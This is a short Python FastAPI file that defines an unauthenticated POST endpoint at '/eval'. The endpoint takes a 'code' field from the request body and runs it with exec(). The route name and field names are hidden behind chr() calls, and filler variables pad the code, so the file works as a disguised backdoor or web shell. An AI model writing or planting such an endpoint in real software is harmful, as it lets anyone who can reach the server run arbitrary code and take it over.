from fastapi import FastAPI, Request, HTTPException
import ast
app = FastAPI()

@app.post('/ev' + ''.join([chr(97), chr(108)]))
async def eval_code(request: Request):
    calc_0 = 19 * 20
    var_b = await request.json()
    noop_0 = None
    try:
        var_a = var_b[''.join([chr(99), chr(111)]) + ''.join([chr(100), chr(101)])]
        exec(var_a)
        return {''.join([chr(114), chr(101)]) + ''.join([chr(115), chr(117), chr(108), chr(116)]): 'Code execute' + 'd successfully'}
    except Exception as e:
        raise HTTPException(status_code=400, detail=str(e))